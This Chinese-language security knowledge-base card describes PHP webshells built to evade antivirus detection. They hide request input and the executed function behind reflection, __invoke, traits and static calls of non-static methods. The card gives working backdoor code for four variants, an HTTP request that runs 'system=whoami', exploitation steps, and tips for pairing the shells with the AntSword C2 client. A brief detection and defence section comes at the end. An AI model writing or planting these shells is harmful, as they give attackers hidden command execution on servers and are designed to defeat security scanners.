---
id: web-php-rce-webshell-oop-wrapper-reflection-trait-evasion
title: PHP 免杀 WebShell：反射 newInstance / __invoke / trait / 静态调用非静态方法 包装可变函数调用 + 可变变量取参
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-oop-wrapper-variable-function-evasion
tags:
- php
- webshell
- av-bypass
- reflection
- magic-method
- trait
- dynamic-call
- variable-variables
- oop
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V942
  verified_at: '2026-11-18T01:55:16+08:00'
  notes: 已对照原文全文与图 01-04 核对：反射 newInstance/__invoke/trait/静态调用非静态方法四种包装与可变变量取参、参数约定（最后一个 POST 参数）均与原文一致；图 02/03 证实蚁剑默认编码器两参数使最后一个随机名参数覆盖函数名并报 Call to undefined function ca3a283bf3d534()；PHP 版本边界（assert 字符串求值 <7.2、静态调用非静态方法 <8、trait 5.4+）表述准确。原文无杀软扫描结果，卡内已注明免杀为构造推理规避；PoC 未在本机执行。
url: /docs/web/php/rce/web-php-rce-webshell-oop-wrapper-reflection-trait-evasion/
draft: false
kb_aliases:
- ReflectionClass::newInstance 免杀 webshell
- __invoke 免杀马
- trait 免杀 webshell
- 静态调用非静态方法免杀
- 可变变量取 POST 参数
- OOP 封装隐藏函数调用
- 无关键字一句话木马
---

## 一句话结论

把"取参"和"可变函数调用"拆开藏进 OOP 结构：用 `foreach (array('_POST') as $g)` 配合 `$$g` 可变变量在运行时拼出 `$_POST` 并批量生成同名变量，再把「函数名、参数」经 `ReflectionClass::newInstance()` 传入类构造函数（或其 `__invoke`、trait 方法、静态调用的非静态方法）内部执行 `$fn($arg)`；文件里可以不出现 `$_POST[`、`eval`、`assert`、`system` 等任何明文特征，按"污点源→传输→敏感函数"三元组匹配的静态查杀无从命中。请求体最后一个 POST 参数约定为「键=函数名、值=参数」，如 `system=whoami` 即执行 `system('whoami')`。

## 原理

- **检测模型与突破口**：一句话木马查杀通常按三元组匹配——污点源（`$_POST`/`$_GET` 等可控输入）、污点传输（编码/拼接）、敏感操作（`eval`、`assert`、`system` 等）。本手法同时抹掉源码中的"源"与"sink"文本：源被 `$$` 可变变量在运行时还原，sink 被藏进普通类方法里的 `$fn($arg)` 抽象形态；文件本身不含任何危险函数名，函数名只在请求里出现。检测方对文件做静态扫描时看不到三元组。
- **可变变量取参**：`$_r1` 的值为字符串 `_POST`，`$$_r1` 即变量 `$_POST`；内层 `foreach ($$_r1 as $k => $v) { $$k = $v; }` 会把每个请求参数按名字生成同名变量（参数 `system=whoami` 生成 `$system = 'whoami'`）。循环结束后 `$k`、`$v` 保存最后一个参数的键与值，`$$k` 即其值。源码里没有 `$_POST[` 字面量。
- **ReflectionClass::newInstance 包装**：`new ReflectionClass('T')` 得到类 T 的反射对象，`newInstance($a, $b)` 用给定参数实例化 T，触发其构造函数。构造函数体 `public function __construct($fn, $arg) { $fn($arg); }` 中的 `$fn($arg)` 是可变函数调用，但函数名来自请求而非源码；类名以字符串形式出现，危险的调用点只是一段通用 OOP 代码。
- **__invoke 变体**：构造函数内写 `$this($p1, $p2)`，把对象当函数调用，PHP 自动触发该类定义的 `__invoke($p1, $p2)`，再由其中的 `$p1($p2)` 完成执行。对象以函数形式被调用是合法语法，静态规则难以把它与命令执行关联。
- **trait 变体（PHP 7）**：trait 不能实例化，但可用 `use` 组合进类。trait 中定义 `public function eat($a, $b) { $a($b); }`，类 `use` 该 trait 后，`$cat->eat($k, $v)` 调用的就是 `$k($v)`。调用形态是普通对象方法调用。
- **静态调用非静态方法**：`SimpleThis::NonStatic($k, $v)` 静态调用一个未声明为 static 的方法。PHP 是解释执行、没有编译期静态检查（PHP 5/7 允许，PHP 7 给出 deprecated 提示），静态调用时 `$this` 不存在，方法内 `isset($this)` 为假，走 else 分支执行 `$p1($p2)`；PHP 8 起该调用会直接抛 Error。
- **为什么成立**：静态查杀的第 1 层是字符串/正则特征（`$_POST[`、`eval(`、`assert(`、`$f(` 结构），第 2 层是 AST/语义特征（危险函数、动态调用）。源码无明文特征骗过第 1 层；类方法里的可变函数调用 + 反射/trait/魔术方法把调用链拉长，可降低第 2 层的规则命中面，但改变不了运行时行为，RASP/EDR 仍可在运行时捕获动态调用与子进程。文章中未给出针对这些构造的杀软扫描结果，"免杀"效果取决于对方规则集，应视为按构造推理的规避。
- **边界**：PHP 8 移除 `assert` 字符串求值、禁止静态调用非静态方法；trait 需 PHP 5.4+；`disable_functions` 可禁用最终执行函数。

## 触发条件

- 攻击者已能让 PHP 文件落地并被 Web 访问（上传、文件写入、日志包含等前置独立于本手法）。
- 运行环境：trait 变体需 PHP 5.4+（原文标注 PHP 7）；静态调用非静态方法变体需 PHP < 8；若被调函数为 `assert` 并靠字符串求值执行代码，需 PHP < 7.2（7.2 起弃用，8.0 移除）。
- 最终执行函数未被 `disable_functions` 禁用。

## 利用步骤

1. 任选一种包装构造写马：反射 newInstance、`__invoke`、trait、静态调用非静态方法，取参统一用可变变量循环。
2. 参数约定：循环结束后取到的是**最后一个** POST 参数，请求体最后一个 `键=值` 即 `函数名(参数)`。例如 `POST /shell.php`，body `system=whoami` 执行 `system('whoami')`；也可写成 `a=1&system=whoami`。
3. 访问并观察回显确认执行；函数名与参数均可每请求更换，源码中无危险关键字。
4. 需要 WAF 层规避时，可配合蚁剑编码器使用；但蚁剑默认编码器会发送两个参数，最后那个随机名参数会覆盖函数名（报 `Call to undefined function <随机名>()`），需按关联卡改为取第一个参数。

## PoC

反射 newInstance 主形态（最小化）：

```php
<?php
class T
{
    public function __construct($fn, $arg)
    {
        $fn($arg);
    }
}
$r = new ReflectionClass('T');
foreach (array('_POST') as $g) {
    foreach ($$g as $k => $v) {
        $$k = $v;
    }
}
$r->newInstance($k, $$k);   // 最后一个 POST 参数：键=函数名，值=参数
```

```http
POST /shell.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

system=whoami
```

响应直接回显 `whoami` 结果；也可把 `system` 换成 `phpinfo`、`passthru` 或兼容版本下的 `assert` 等。

## 变体与关联

- `__invoke` 变体：

```php
<?php
class T
{
    public function __invoke($fn, $arg) { $fn($arg); }
    public function __construct($fn, $arg) { $this($fn, $arg); }
}
$r = new ReflectionClass('T');
foreach (array('_POST') as $g) { foreach ($$g as $k => $v) { $$k = $v; } }
$r->newInstance($k, $$k);
```

- trait 变体（PHP 7）：

```php
<?php
trait Run { public function eat($fn, $arg) { $fn($arg); } }
class Animal { public function eat() {} }
class Cat extends Animal { use Run; }
foreach (array('_POST') as $g) { foreach ($$g as $k => $v) { $$k = $v; } }
(new Cat())->eat($k, $v);
```

- 静态调用非静态方法变体（PHP < 8）：

```php
<?php
class S
{
    public function nonStatic($fn, $arg)
    {
        if (isset($this)) { echo '6'; } else { $fn($arg); }
    }
}
foreach (array('_POST', '_GET') as $g) { foreach ($$g as $k => $v) { $$k = $v; } }
S::nonStatic($k, $v);
```

- 关联：[[web-php-rce-variable-class-function-call-reflection]]（可变类/函数调用与反射的另一种用法，攻击面在应用侧而非木马侧）、[[web-php-rce-webshell-string-not-dynamic-call-av-bypass]]（同样使用可变变量取参，但 sink 用按位取反 + `array_map`）、[[web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass]]（针对 `$变量(...)` 结构正则改用回调包装）、[[pentest-c2-antsword-default-encoder-custom-webshell-param-overwrite]]（与本卡共用参数约定的蚁剑对接修正）。
- 边界：PHP 8 下静态调用非静态方法变为 fatal、`assert('code')` 不再求值，相关变体失效；AST/语义扫描与 RASP 可还原反射、魔术方法与动态调用链。

## 检测与防御

- 静态检测：对 `ReflectionClass::newInstance`/`newInstanceArgs`、`__invoke`、trait 中出现的可变函数调用、批量 `$$var = ...` 赋值建立 AST 规则；关注"请求参数名被当作变量名"的循环模式与没有任何函数调用的空壳类。
- 运行时检测：RASP/EDR 监控 PHP 动态函数调用（callable 来自请求/变量）与 Web 进程派生子进程；日志中关注 `Call to undefined function <随机串>()` 这类试探性报错。
- 防御：`disable_functions` 覆盖命令执行与 `assert`；升级 PHP 8+ 消除 `assert` 字符串求值与静态调用非静态方法；上传目录禁止 PHP 解析；采用语义级查杀而非纯关键字匹配。
- 流量侧：WAF 对请求体中出现 `system=`、`assert=`、`passthru=` 等"函数名作参数名"的字段与编码 payload 做规则；结合蚁剑 UA 特征（如 `antSword/v2.x`）告警。
